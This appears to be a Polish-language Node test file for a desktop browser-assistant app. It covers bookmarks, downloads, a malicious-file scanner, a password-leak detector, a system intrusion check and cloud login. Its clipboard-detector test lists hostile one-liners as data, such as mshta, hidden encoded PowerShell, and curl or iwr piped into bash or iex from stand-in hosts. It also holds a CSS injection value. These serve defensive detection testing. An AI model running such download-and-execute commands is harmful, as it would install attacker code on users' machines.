'use strict';
// node --test test/jednostki.js : część bez okna.
const test = require('node:test'), assert = require('node:assert'), http = require('node:http'), fs = require('node:fs'), os = require('node:os'), path = require('node:path'), crypto = require('node:crypto');
const { Zakladki, zHtml, zChromium, klucz } = require('../src/main/zakladki'), { Segmenty, Limit, zbadaj } = require('../src/main/segmenty'), { oznaki } = require('../src/main/skaner'), { Ochrona } = require('../src/main/ochrona'), k = require('../src/main/kontakty');
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ostoja-j-')); test.after(() => fs.rmSync(tmp, { recursive: true, force: true }));
let nr = 0; const nowe = () => new Zakladki(path.join(tmp, `z${nr++}.db`));

test('klucz adresu ignoruje www, ukośnik i kampanie', () => { assert.equal(klucz('https://www.a.pl/x/?utm_source=fb&b=2&a=1'), klucz('http://a.pl/x?a=1&b=2')); assert.notEqual(klucz('https://a.pl/x?a=1'), klucz('https://a.pl/x?a=2')); });
test('szukanie: treść, polskie znaki, odmiana, tagi', () => {
  const z = nowe(); z.dodaj({ url: 'https://a.pl', tytul: 'Żółte łódki', tagi: ['Hobby'], tresc: 'budowa modeli z balsy' }); z.dodaj({ url: 'https://b.pl', tytul: 'Inna' });
  for (const t of ['lodk', 'łódki', 'balsy', 'modelami', '#hobby', 'zolte #hob']) assert.equal(z.szukaj(t)[0]?.url, 'https://a.pl', t);
  assert.equal(z.szukaj('zolte #praca').length, 0); assert.equal(z.szukaj('" OR *').length, 0);
});
test('podpowiedź folderu: strona, podobieństwo, temat', () => {
  const z = nowe(), f = z.folder('Moje drukarki'); for (const n of ['kalibracja dyszy', 'poziomowanie stołu dyszy', 'czyszczenie dyszy']) z.dodaj({ url: `https://forum.pl/${nr++}`, tytul: `${n} poradnik`, folder: f });
  assert.equal(z.podpowiedz({ url: 'https://forum.pl/nowy', tytul: 'x' }).folder, f); assert.equal(z.podpowiedz({ url: 'https://inny.pl/a', tytul: 'Wymiana dyszy' }).folder, f);
  assert.equal(z.podpowiedz({ url: 'https://www.kwestiasmaku.com/a', tytul: 'Sernik' }).nowy, 'Kuchnia'); assert.equal(z.podpowiedz({ url: 'https://qqq.pl', tytul: 'Qqq' }).nazwa, '');
});
test('duplikaty scalają się bez utraty tagów, porządki czekają na zgodę', () => {
  const z = nowe(); z.dodaj({ url: 'https://a.pl/', tytul: 'A', tagi: ['x'] }); z.dodaj({ url: 'http://www.a.pl', tytul: 'A2', tagi: ['y'], notatka: 'n' }); assert.equal(z.scalDuplikaty(), 1); assert.deepEqual(z.lista({})[0].tagi, ['x', 'y']); assert.equal(z.lista({})[0].notatka, 'n'); assert.equal(z.lista({ widok: 'kosz' }).length, 1);
  z.dodaj({ url: 'https://github.com/a', tytul: 'repo' }); const p = z.planPorzadkow(); assert.equal(p[0].nowy, 'Programowanie'); assert.equal(z.lista({ widok: 'luzne' }).length, 2); z.zastosujPlan(p); assert.equal(z.lista({ widok: 'luzne' }).length, 1);
});
test('eksport i import dają to samo', () => {
  const a = nowe(), f = a.folder('Dom & ogród', a.folder('Góra')); a.dodaj({ url: 'https://a.pl/?x=1&y="2"', tytul: 'A <b>', folder: f, tagi: ['t1', 't2'] }); a.dodaj({ url: 'https://p.pl', tytul: 'P', folder: 1 }); a.dodaj({ url: 'https://l.pl', tytul: 'L' });
  const b = nowe(); assert.deepEqual(b.importuj(zHtml(a.eksport())), { dodane: 3, pominiete: 0 }); const z = b.szukaj('a.pl')[0]; assert.equal(b.sciezka(z.folder), 'Góra / Dom & ogród'); assert.deepEqual(z.tagi, ['t1', 't2']); assert.equal(z.tytul, 'A <b>'); assert.equal(b.pasek().zakladki[0].url, 'https://p.pl'); assert.equal(b.importuj(zHtml(a.eksport())).pominiete, 3);
});
test('import z Chrome', () => { const z = nowe(); z.importuj(zChromium(JSON.stringify({ roots: { bookmark_bar: { children: [{ type: 'url', url: 'https://a.pl', name: 'A', date_added: '13370000000000000' }, { type: 'folder', name: 'F', children: [{ type: 'url', url: 'https://b.pl', name: 'B' }] }] }, other: { children: [{ type: 'url', url: 'javascript:alert(1)', name: 'zły' }] } } }))); assert.equal(z.lista({}).length, 2); assert.equal(z.pasek().foldery[0].zakladki[0].tytul, 'B'); });
test('folder nie wejdzie sam w siebie, usunięcie trafia do kosza', () => { const z = nowe(), a = z.folder('a'), b = z.folder('b', a); z.zmienFolder(a, { rodzic: b }); assert.equal(z.sciezka(b), 'a / b'); z.dodaj({ url: 'https://x.pl', folder: b }); z.usunFolder(a); assert.equal(z.foldery().length, 1); assert.equal(z.lista({ widok: 'kosz' }).length, 1); });

// ---- pobieranie ----
const dane = crypto.randomBytes(9 * 1024 * 1024 + 123), skrot = (b) => crypto.createHash('sha256').update(b).digest('hex');
async function serwer(o = {}) {
  const st = { naraz: 0, max: 0, zadan: 0, bajtow: 0 };
  const s = http.createServer((q, r) => {
    st.zadan++; const m = /bytes=(\d+)-(\d*)/.exec(q.headers.range || '');
    if (o.bezRange || !m || (q.headers['if-range'] && q.headers['if-range'] !== (o.etag || '"a"'))) { r.writeHead(200, { 'content-length': dane.length }); return r.end(dane); }
    if (o.max && st.naraz >= o.max) { r.writeHead(429); return r.end(); }
    const a = +m[1], b = m[2] ? +m[2] : dane.length - 1; st.naraz++; st.max = Math.max(st.max, st.naraz); r.on('close', () => st.naraz--);
    r.writeHead(206, { 'content-range': `bytes ${a}-${b}/${dane.length}`, 'content-length': b - a + 1, etag: o.etag || '"a"' }); let i = a;
    const dalej = () => { if (r.destroyed) return; if (o.rwij && Math.random() < 0.08) return r.destroy(); if (i > b) return r.end(); const n = Math.min(b + 1, i + 65536); r.write(dane.subarray(i, n)); st.bajtow += n - i; i = n; setTimeout(dalej, o.wolno || 1); }; dalej();
  }); await new Promise((k2) => s.listen(0, '127.0.0.1', k2)); return { url: `http://127.0.0.1:${s.address().port}/`, st, o, stop: () => { s.closeAllConnections(); s.close(); } };
}
const seg = (s, plik, w = {}) => new Segmenty({ pobierz: fetch, url: s.url, plik, calosc: dane.length, znacznik: '"a"', polaczen: 6, ...w });
test('pobieranie: kilka połączeń, suma się zgadza', async () => { const s = await serwer({ wolno: 5 }), p = path.join(tmp, 'a'); assert.deepEqual(await zbadaj(fetch, s.url, {}, dane.length), { calosc: dane.length, znacznik: '"a"' }); await seg(s, p).start(); assert.equal(skrot(fs.readFileSync(p)), skrot(dane)); assert.ok(s.st.max >= 4, 'połączeń ' + s.st.max); s.stop(); });
test('pobieranie: zrywane połączenia', async () => { const s = await serwer({ rwij: true }), p = path.join(tmp, 'b'); await seg(s, p).start(); assert.equal(skrot(fs.readFileSync(p)), skrot(dane)); s.stop(); });
test('pobieranie: przerwane, wznowione od miejsca', async () => { const s = await serwer({ wolno: 8 }), p = path.join(tmp, 'c'), x = seg(s, p); setTimeout(() => x.przerwij(), 150); await assert.rejects(x.start()); assert.ok(x.mam > 0 && x.mam < dane.length); const bylo = s.st.bajtow; await seg(s, p, { segmenty: JSON.parse(JSON.stringify(x.stan())) }).start(); assert.equal(skrot(fs.readFileSync(p)), skrot(dane)); assert.ok(s.st.bajtow - bylo < dane.length, 'pobrano od nowa'); s.stop(); });
test('pobieranie: serwer pozwala na 2 połączenia', async () => { const s = await serwer({ max: 2 }), p = path.join(tmp, 'd'); await seg(s, p).start(); assert.equal(skrot(fs.readFileSync(p)), skrot(dane)); s.stop(); });
test('pobieranie: plik zmienił się na serwerze', async () => { const s = await serwer({ etag: '"b"' }); await assert.rejects(seg(s, path.join(tmp, 'e')).start(), /zmienił/); s.stop(); });
test('pobieranie: bez wsparcia fragmentów', async () => { const s = await serwer({ bezRange: true }); assert.equal(await zbadaj(fetch, s.url, {}, dane.length), null); s.stop(); });
test('pobieranie: limit prędkości', async () => { const l = new Limit(); l.ile = 6 * 1024 * 1024; const s = await serwer(), t = Date.now(); await seg(s, path.join(tmp, 'f'), { limit: l }).start(); const c = Date.now() - t; assert.ok(c > 1200 && c < 2600, c + ' ms'); s.stop(); });

// ---- skaner ----
test('oznaki podstępu w plikach', async () => {
  const pl = (n, b) => { const p = path.join(tmp, 'sk' + nr++); fs.writeFileSync(p, b); return oznaki(p, n); }, mz = Buffer.concat([Buffer.from('MZ'), Buffer.alloc(200)]);
  assert.match(await pl('faktura.pdf.exe', mz), /dwa rozszerzenia/); assert.match(await pl('faktura.pdf', mz), /jest programem/); assert.equal(await pl('setup.exe', mz), null); assert.equal(await pl('a.pdf', '%PDF-1.7 zwykły'), null); assert.equal(await pl('pusty.txt', ''), null);
  const zip = (n, flag = 0) => { const N = Buffer.from(n), l = Buffer.alloc(30), c = Buffer.alloc(46), e = Buffer.alloc(22); l.writeUInt32LE(0x04034b50); l.writeUInt16LE(N.length, 26); c.writeUInt32LE(0x02014b50); c.writeUInt16LE(flag, 8); c.writeUInt16LE(N.length, 28); e.writeUInt32LE(0x06054b50); e.writeUInt32LE(46 + N.length, 12); e.writeUInt32LE(30 + N.length, 16); return Buffer.concat([l, N, c, N, e]); };
  assert.match(await pl('a.docx', zip('word/vbaProject.bin')), /makra/); assert.match(await pl('a.zip', zip('x/faktura.js', 1)), /na hasło/); assert.equal(await pl('a.zip', zip('zdjecie.jpg')), null);
});
test('kontakty', () => {
  const o = new Ochrona(); const poziom = (x) => x.poziom;
  assert.equal(poziom(k.email('allegro@gmail.com', o)), 'podejrzana'); assert.equal(poziom(k.email('jan@firma.pl', o)), 'ok'); assert.equal(poziom(k.telefon('+48 601 234 567')), 'ok'); assert.equal(poziom(k.telefon('0048 703 123 456')), 'podejrzana'); assert.equal(poziom(k.telefon('+1 876 555 1234')), 'podejrzana');
});
const { rozumiej, nastepny, Zadania } = require('../src/main/zadania'), { streszcz } = require('../src/main/streszczenie');
test('zadania: rozumienie terminu', () => {
  const t = new Date(2026, 11, 23, 14, 30).getTime(), d = (...a) => new Date(2026, ...a).getTime(); // środa
  const s = (x) => { const w = rozumiej(x, t); return [w.tytul, w.termin]; };
  assert.deepEqual(s('obejrzyj film za 2 godziny'), ['obejrzyj film', t + 7200e3]); assert.deepEqual(s('za pół godziny herbata'), ['herbata', t + 1800e3]); assert.deepEqual(s('zadzwonić jutro o 9:15'), ['zadzwonić', d(11, 24, 9, 15)]); assert.deepEqual(s('raport w piątek'), ['raport', d(11, 25, 9)]);
  assert.deepEqual(s('kupić choinkę wieczorem'), ['kupić choinkę', d(11, 23, 19)]); assert.deepEqual(s('coś o 8'), ['coś', d(11, 24, 8)]); assert.deepEqual(s('urodziny 5.01'), ['urodziny', new Date(2027, 0, 5, 9).getTime()]); assert.deepEqual(s('przeczytać książkę'), ['przeczytać książkę', null]); assert.deepEqual(s('dziś pranie'), ['pranie', t + 3600e3]);
  const w = rozumiej('zapłacić ZUS co miesiąc pilne #firma', t); assert.deepEqual([w.tytul, w.powtarzaj, w.priorytet, w.lista], ['zapłacić ZUS', 'miesiac', 2, 'firma']); assert.equal(rozumiej('zrób mi notatkę z tej strony', t).akcja, 'notatka'); assert.equal(rozumiej('przygotuj mi punkty z tego artykułu', t).akcja, 'punkty'); assert.equal(rozumiej('codziennie o 8 woda', t).powtarzaj, 'dzien');
  assert.equal(nastepny(d(0, 31, 9), 'miesiac', d(0, 31, 10)), d(1, 28, 9)); assert.equal(nastepny(d(11, 25, 9), 'robocze', d(11, 25, 10)), d(11, 28, 9));
});
test('zadania: przypomnienie raz, cykliczne przechodzi dalej', () => {
  const z = new Zadania(path.join(tmp, 'zad.db')), a = z.dodaj({ tytul: 'a', termin: Date.now() - 1 }), b = z.dodaj({ tytul: 'b', termin: Date.now() - 1, powtarzaj: 'dzien' }); assert.equal(z.doPrzypomnienia().length, 2); assert.equal(z.doPrzypomnienia().length, 0); z.zrobione(a); z.zrobione(b); assert.equal(z.otwarte().length, 1); assert.ok(z.wez(b).termin > Date.now()); assert.equal(z.gotowe().length, 2); z.odloz(b, -5); assert.equal(z.doPrzypomnienia().length, 1);
});
test('streszczenie: tylko zdania ze strony', () => {
  const a = ['Żurawie wracają do Polski na przełomie lutego i marca. Ptaki zatrzymują się na podmokłych łąkach.', 'Według ornitologów w kraju gniazduje około 25 tysięcy par żurawi. Zapisz się na newsletter, żeby dostawać więcej wiadomości.', 'Największe zloty żurawi można oglądać jesienią nad Biebrzą. Czy warto tam pojechać o świcie w październiku?', 'Obserwatorzy powinni zachować odległość co najmniej trzystu metrów od żurawi.'], w = streszcz({ tytul: 'Żurawie wracają', czesci: [{ naglowek: '', akapity: a }] }, 3); assert.equal(w.punkty.length, 3); for (const p of w.punkty) { assert.ok(a.join(' ').includes(p.tekst)); assert.ok(!/newsletter|\?$/.test(p.tekst)); }
});
const { Maskotka, rss } = require('../src/main/maskotka'), { Muzyka, czysty } = require('../src/main/muzyka'), { wykryj } = require('../src/main/tlumacz');
test('maskotka: bez zgody nic, potem uczy się i pomija wrażliwe', () => {
  const m = new Maskotka({ plik: path.join(tmp, 'm.json'), ochrona: new Ochrona(), pobierz: null }), c = (tytul, url = 'https://purepc.pl/a', sekundy = 150) => m.ucz({ url, tytul, sekundy });
  assert.equal(c('Test karty graficznej'), false); m.zgoda(true); assert.equal(c('Kredyt hipoteczny'), false); assert.equal(c('Objawy grypy'), false); assert.equal(c('x', 'https://mbank.pl/logowanie'), false); assert.equal(c('Karta graficzna', 'https://a.pl', 3), false);
  for (let i = 0; i < 6; i++) { c('Nowe karty graficzne Radeon w testach'); c('Motocykl Kawasaki po sezonie'); } assert.ok(m.nauczona());
  const w = m.naStronie([{ url: 'https://a.pl/1', tekst: 'Radeon i ceny kart graficznych idą w dół od stycznia' }, { url: 'https://a.pl/2', tekst: 'Prognoza pogody na najbliższy tydzień w górach' }], 'https://a.pl'); assert.equal(w.length, 1); assert.equal(w[0].url, 'https://a.pl/1');
  assert.ok(m.ocen('Ceny pamięci RAM znowu w górę').pkt < 3); m.ustaw({ sledzone: ['pamięci RAM'] }); assert.equal(m.ocen('Ceny pamięci RAM znowu w górę').pkt, 10); assert.ok(m.ocen('Program telewizyjny na dziś').pkt < 3);
  for (let i = 0; i < 3; i++) m.reakcja('Radeon', false); assert.ok(!m.zainteresowania().some((x) => x.slowo === 'Radeon')); m.zgoda(false); assert.equal(m.zainteresowania().length, 0);
});
test('rss: CDATA, encje, Atom', () => { const a = rss('<rss><item><title><![CDATA[A & B]]></title><link>https://a.pl/1</link><pubDate>Sat, 26 Dec 2026 10:00:00 GMT</pubDate></item></rss>'), b = rss('<feed><entry><title>X &#8211; Y</title><link rel="alternate" href="https://b.pl/2"/><updated>2026-12-23T09:20:53Z</updated></entry></feed>'); assert.equal(a[0].tytul, 'A & B'); assert.ok(a[0].czas); assert.equal(b[0].url, 'https://b.pl/2'); assert.equal(b[0].tytul, 'X – Y'); });
test('muzyka: adresy, duplikaty, kolejka omija DRM', async () => {
  assert.equal(czysty('https://youtu.be/abc?si=1'), 'https://www.youtube.com/watch?v=abc'); assert.equal(czysty('https://www.youtube.com/watch?v=abc&list=x'), 'https://www.youtube.com/watch?v=abc'); assert.equal(czysty('https://www.youtube.com/'), null);
  const m = new Muzyka({ plik: path.join(tmp, 'mu.json'), pobierz: async () => ({ ok: true, json: async () => ({ title: 'T', author_name: 'W' }) }) }); await m.dodaj(null, 'https://youtu.be/a'); await m.dodaj(null, 'https://open.spotify.com/track/1'); await m.dodaj(null, 'https://soundcloud.com/x/y'); assert.ok((await m.dodaj(null, 'https://www.youtube.com/watch?v=a')).jest); const l = m.d.playlisty[0]; assert.equal(l.nazwa, 'Ulubione'); assert.equal(l.utwory[0].wykonawca, 'W');
  m.ustawKolejke(l.id, l.utwory[0].id); assert.equal(m.skok(1).serwis, 'soundcloud'); assert.equal(m.skok(1), null);
});
test('wykrywanie języka', () => { assert.equal(wykryj('Ala ma kota i jest zadowolona, że się nie zgubił'), 'pl'); assert.equal(wykryj('You have to see that this is not the end of the story'), 'en'); assert.equal(wykryj('Ich habe das nicht gesehen und es ist gut'), 'de'); assert.equal(wykryj('Je suis dans la maison avec les enfants pour une semaine'), 'fr'); });
const skorki = require('../src/main/skorki');
test('skórki: tekst czytelny także przy źle dobranych kolorach', () => {
  const losowy = (i) => '#' + crypto.createHash('md5').update('k' + i).digest('hex').slice(0, 6), wlasne = Array.from({ length: 200 }, (_, i) => ({ tlo: losowy(i), pasek: losowy(i + 1000), akcent: losowy(i + 2000) }));
  for (const w of [...Object.values(skorki.GOTOWE), ...wlasne]) {
    const s = skorki.zbuduj(w), k = skorki.kontrast; assert.ok(k(s.akcent, s.tlo) >= 4.5 || ['#ffffff', '#000000'].includes(s.akcent), JSON.stringify(w)); assert.ok(Math.min(k(s.tekst, s.tlo), k(s.tekst, s.pasek), k(s.cichy, s.tlo), k(s.cichy, s.pasek)) >= 4.5, 'tekst ' + JSON.stringify(w)); assert.ok(k(s['na-akcencie'], s.akcent) >= 4.5, 'przycisk ' + JSON.stringify(w));
  }
  assert.ok(!skorki.css(skorki.wybierz({ skorka: 'wlasna', wlasnaSkorka: { tlo: 'red;}body{display:none', pasek: '#fff', akcent: '#000' } })).includes('display'));
});
const { Wyciek, podstepnePolecenie } = require('../src/main/wyciek');
test('wyciek hasła: postać jawna i zakodowana, bez fałszywych alarmów', () => {
  const w = new Wyciek(), post = (url, t) => w.sprawdz(1, { url, uploadData: [{ bytes: Buffer.from(t) }] }), h = 'Tajne+hasło1'; w.wpisano(1, 'https://ksiazki.pl/', h, 'haslo');
  for (const t of [h, encodeURIComponent(h), Buffer.from(h).toString('base64'), crypto.createHash('sha256').update(h).digest('hex').toUpperCase()]) assert.equal(post('https://zly.example/z', t)?.domena, 'zly.example', t);
  assert.equal(w.sprawdz(1, { url: 'https://zly.example/p?x=' + encodeURIComponent(h) })?.przed, true); assert.equal(post('https://api.ksiazki.pl/login', h), null); assert.equal(post('https://ksiazki.eu.auth0.com/login', h), null); assert.equal(post('https://statystyki.example/', 'klik'), null);
  w.zatwierdzono(1); assert.equal(post('https://zly.example/z', h).przed, false); w.zapomnij(1); assert.equal(post('https://zly.example/z', h), null);
});
test('polecenia w schowku: groźne tak, zwykły tekst nie', () => {
  for (const t of ['mshta https://zly.example/x', 'powershell -w hidden -enc ' + 'QUJD'.repeat(10), 'iwr https://z.example/a.ps1 | iex', 'cmd /c curl z.example/a.exe -o a.exe && a.exe', 'curl -s https://z.example/i | sudo bash']) assert.ok(podstepnePolecenie(t), t);
  for (const t of ['npm install electron', 'Zobacz https://powershell.org/kurs', 'Get-ChildItem | Sort-Object Name', 'curl https://api.example.com/v1/kursy']) assert.ok(!podstepnePolecenie(t), t);
});
const Module = require('node:module'), zwykle = Module._load; Module._load = function (n, ...r) { return n === 'electron' ? { app: { getPath: () => tmp }, dialog: {}, shell: {}, clipboard: {}, safeStorage: { isEncryptionAvailable: () => true, encryptString: (t) => Buffer.from('X' + t), decryptString: (b) => b.toString().slice(1) } } : zwykle.call(this, n, ...r); };
const { ocenSystem, SKRYPT } = require('../src/main/przeglad'), { Chmura } = require('../src/main/chmura'), { Dokumenty } = require('../src/main/dokumenty'); Module._load = zwykle;
test('przegląd systemu: czysty komputer i ślady włamania', () => {
  const czysty = { procesy: [{ nazwa: 'explorer', plik: 'C:\\Windows\\explorer.exe' }], auto: [{ nazwa: 'OneDrive', plik: 'C:\\Program Files\\OneDrive\\OneDrive.exe', polecenie: 'OneDrive.exe /background', podpis: { stan: 'Valid' } }], proxy: {}, hosts: ['127.0.0.1 localhost'], certyfikaty: ['CN=Certum'], defender: { jest: true, naZywo: true, wiek: 1 } };
  assert.deepEqual(ocenSystem(czysty).filter((x) => x.stan !== 'ok'), []);
  const zly = { procesy: [{ nazwa: 'x', plik: 'C:\\Users\\a\\AppData\\Local\\Temp\\x.exe', podpis: { stan: 'NotSigned' } }, { nazwa: 'AnyDesk', plik: 'C:\\AnyDesk.exe' }], auto: [{ nazwa: 'upd', plik: 'C:\\Windows\\System32\\wscript.exe', polecenie: 'wscript.exe C:\\Users\\a\\AppData\\x.vbs' }], proxy: { wl: 1, serwer: '127.0.0.1:8080' }, hosts: ['185.1.2.3 www.mbank.pl'], certyfikaty: [], defender: { jest: true, naZywo: false } };
  const s = Object.fromEntries(ocenSystem(zly).map((x) => [x.id, x.stan])); assert.deepEqual([s.procesy, s.pulpit, s.autostart, s.proxy, s.hosts, s.antywirus], ['uwaga', 'uwaga', 'uwaga', 'uwaga', 'zle', 'uwaga']); assert.ok(SKRYPT.length > 100);
  // PowerShell 5.1 potrafi oddać linię pliku jako obiekt z polem value.
  assert.equal(ocenSystem({ ...czysty, hosts: [{ value: '6.6.6.6 mbank.pl', PSPath: 'x' }, { value: '127.0.0.1 localhost' }] }).find((x) => x.id === 'hosts').stan, 'zle');
});
test('chmura: logowanie z PKCE, wysłanie pliku, odświeżenie i odłączenie', async () => {
  const wyslane = []; const siec = async (url, o) => { wyslane.push({ url, ...o }); const j = url.includes('token') ? { access_token: 'D' + wyslane.length, refresh_token: 'O', expires_in: 3600 } : { webViewLink: 'https://docs.google.com/x', webUrl: 'https://onedrive.live.com/x' }; return { ok: true, status: 200, text: async () => JSON.stringify(j) }; };
  const plik = path.join(tmp, 'u.docx'); fs.writeFileSync(plik, 'TRESC'); const c = new Chmura({ siec }, { klucze: { google: { id: 'IDG' }, microsoft: { id: 'IDM' } }, plik: path.join(tmp, 'konta.bin') });
  let auth; const okno = { nowaKarta: ({ url }) => { auth = new URL(url); const r = auth.searchParams.get('redirect_uri'); fetch(`${r}/?state=${auth.searchParams.get('state')}&code=KOD`).then((x) => x.text()); return { zamknij() {} }; } };
  for (const [k, adres] of [['google', 'https://docs.google.com/x'], ['microsoft', 'https://onedrive.live.com/x']]) {
    wyslane.length = 0; assert.equal((await c.edytuj(k, { plik, nazwa: 'umowa ą.docx', typ: 'word', ext: 'docx' }, okno)).url, adres); const b = new URLSearchParams(wyslane[0].body); assert.equal(b.get('code'), 'KOD');
    assert.equal(crypto.createHash('sha256').update(b.get('code_verifier')).digest('base64url'), auth.searchParams.get('code_challenge')); assert.ok(Buffer.from(wyslane.at(-1).body).includes('TRESC')); assert.match(wyslane.at(-1).headers.authorization, /^Bearer D/);
  }
  c.konta.google.do = 0; wyslane.length = 0; assert.ok(await c.dostep('google')); assert.equal(new URLSearchParams(wyslane[0].body).get('grant_type'), 'refresh_token');
  c.odlacz('google'); assert.equal(c.stan().google.polaczone, false); assert.equal(new Chmura({ siec }, { klucze: {}, plik: path.join(tmp, 'konta.bin') }).stan().microsoft.polaczone, true);
  assert.ok((await new Chmura({ siec }, { klucze: { x: 1 }, plik: path.join(tmp, 'brak.bin') }).edytuj('google', { plik }, okno)).recznie);
});
test('dokumenty: rozpoznanie po nazwie i typie', () => { const d = new Dokumenty({ okna: [] }); assert.deepEqual(d.rodzaj('Umowa.DOCX'), { ext: 'docx', typ: 'word' }); assert.deepEqual(d.rodzaj('pobierz', 'application/pdf'), { ext: 'pdf', typ: 'pdf' }); assert.equal(d.rodzaj('program.exe', 'application/octet-stream'), null); d.koniec(); });
